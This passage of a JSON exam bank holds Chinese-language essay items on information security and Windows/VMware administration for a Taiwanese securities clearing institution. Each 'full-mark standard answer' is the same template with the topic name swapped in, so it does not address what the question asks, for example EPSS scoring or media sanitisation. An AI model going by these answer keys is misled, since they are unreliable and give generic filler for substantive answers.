      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：反勒索軟體政策 (嚴禁支付贖金原則)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 294,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "漏洞修補優先級 (EPSS 與 CISA KEV 應用)",
      "stem": "探討現代弱點管理如何結合 CVSS 評分、EPSS (漏洞利用預測評分) 與 CISA KEV (已遭積極利用弱點清單) 決定修補優先序。",
      "keyPoints": [
        "關鍵考點一：針對【漏洞修補優先級 (EPSS 與 CISA KEV 應用)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 漏洞修補優先級 (EPSS 與 CISA KEV 應用) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【漏洞修補優先級 (EPSS 與 CISA KEV 應用)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：漏洞修補優先級 (EPSS 與 CISA KEV 應用)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 295,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "資安文化深植 (全員資安意識考核指標)",
      "stem": "說明如何設計金融機構全員資安素養指標，將資安違規、釣魚演練點擊與通報及時性納入各部門年度 KPI 考核。",
      "keyPoints": [
        "關鍵考點一：針對【資安文化深植 (全員資安意識考核指標)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 資安文化深植 (全員資安意識考核指標) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【資安文化深植 (全員資安意識考核指標)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：資安文化深植 (全員資安意識考核指標)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 296,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "實體安全防護 (資料中心實體與環境控制)",
      "stem": "依據 ISO 27001 實體安全規範，說明集保主機房進出雙重認證門禁、CCTV 全天候錄影與機櫃實體上鎖防護要求。",
      "keyPoints": [
        "關鍵考點一：針對【實體安全防護 (資料中心實體與環境控制)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 實體安全防護 (資料中心實體與環境控制) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【實體安全防護 (資料中心實體與環境控制)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：實體安全防護 (資料中心實體與環境控制)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 297,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "儲存媒體銷毀 (NIST SP 800-88 媒體清除)",
      "stem": "詳細說明淘汰或報廢之伺服器與端點硬碟，如何遵循 NIST SP 800-88 規範執行 Clear (清除)、Purge (消磁) 與 Destroy (實體粉碎)。",
      "keyPoints": [
        "關鍵考點一：針對【儲存媒體銷毀 (NIST SP 800-88 媒體清除)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 儲存媒體銷毀 (NIST SP 800-88 媒體清除) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【儲存媒體銷毀 (NIST SP 800-88 媒體清除)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：儲存媒體銷毀 (NIST SP 800-88 媒體清除)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 298,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "API 安全防護 (OWASP API Security Top 10)",
      "stem": "針對金融開放 API 與轉檔端點，分析物件層級授權失效 (BOLA) 漏洞之威脅，並說明如何落實 API 權限嚴格校驗。",
      "keyPoints": [
        "關鍵考點一：針對【API 安全防護 (OWASP API Security Top 10)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 API 安全防護 (OWASP API Security Top 10) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【API 安全防護 (OWASP API Security Top 10)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：API 安全防護 (OWASP API Security Top 10)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 299,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "內部威脅防護 (UEBA 行為分析與異常探測)",
      "stem": "說明使用者與實體行為分析 (UEBA) 如何透過機器學習基線模型，偵測員工非上班時間異常大批量下載檔案之後門行為。",
      "keyPoints": [
        "關鍵考點一：針對【內部威脅防護 (UEBA 行為分析與異常探測)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 內部威脅防護 (UEBA 行為分析與異常探測) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【內部威脅防護 (UEBA 行為分析與異常探測)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：內部威脅防護 (UEBA 行為分析與異常探測)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 300,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "綜合資安防禦 (集保核心縱深防禦架構規劃)",
      "stem": "【綜合大題】為臺灣集中保管結算所規劃一套涵蓋「周邊與網路邊界、端點與主機安全、身分與存取治理、應用與資料保護、監控與應變」的五層資安縱深防禦 (Defense-in-Depth) 藍圖。",
      "keyPoints": [
        "關鍵考點一：針對【綜合資安防禦 (集保核心縱深防禦架構規劃)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 綜合資安防禦 (集保核心縱深防禦架構規劃) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【綜合資安防禦 (集保核心縱深防禦架構規劃)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：綜合資安防禦 (集保核心縱深防禦架構規劃)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 301,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows Server (AD 整合 DNS)",
      "stem": "說明在 Active Directory 網域中部署 AD 整合型 DNS 區域（Active Directory-Integrated Zone）相較於標準主要區域的兩大關鍵優勢（多主體複寫與安全動態更新），並詳述如何設定僅允許網域成員電腦註冊更新以防範 DNS 紀錄偽造。",
      "keyPoints": [
        "關鍵考點一：針對【Windows Server (AD 整合 DNS)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 Windows Server (AD 整合 DNS) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【Windows Server (AD 整合 DNS)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：Windows Server (AD 整合 DNS)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 302,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows Server (DNS 轉送站)",
      "stem": "集保結算所內部 DNS 無法解析外部網際網路域名，維運人員規劃配置 DNS「轉送站 (Forwarders)」與「條件轉送站 (Conditional Forwarders)」。請比較兩者的適用情境，並說明如何利用具備資安過濾能力的上游 DNS 阻斷惡意 C2 網域名稱解析。",
      "keyPoints": [
        "關鍵考點一：針對【Windows Server (DNS 轉送站)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 Windows Server (DNS 轉送站) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【Windows Server (DNS 轉送站)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：Windows Server (DNS 轉送站)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 303,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows Server (DHCP 網域授權)",
      "stem": "在 Active Directory 樹系中，新安裝的 Windows Server DHCP 伺服器必須完成「授權 (Authorize)」始得運作。請說明此授權機制的背後資安用意、必須由何種層級特權帳號執行授權，以及其如何抵禦內網未經授權之流氓 (Rogue) DHCP 伺服器干擾。",
      "keyPoints": [
        "關鍵考點一：針對【Windows Server (DHCP 網域授權)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 Windows Server (DHCP 網域授權) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
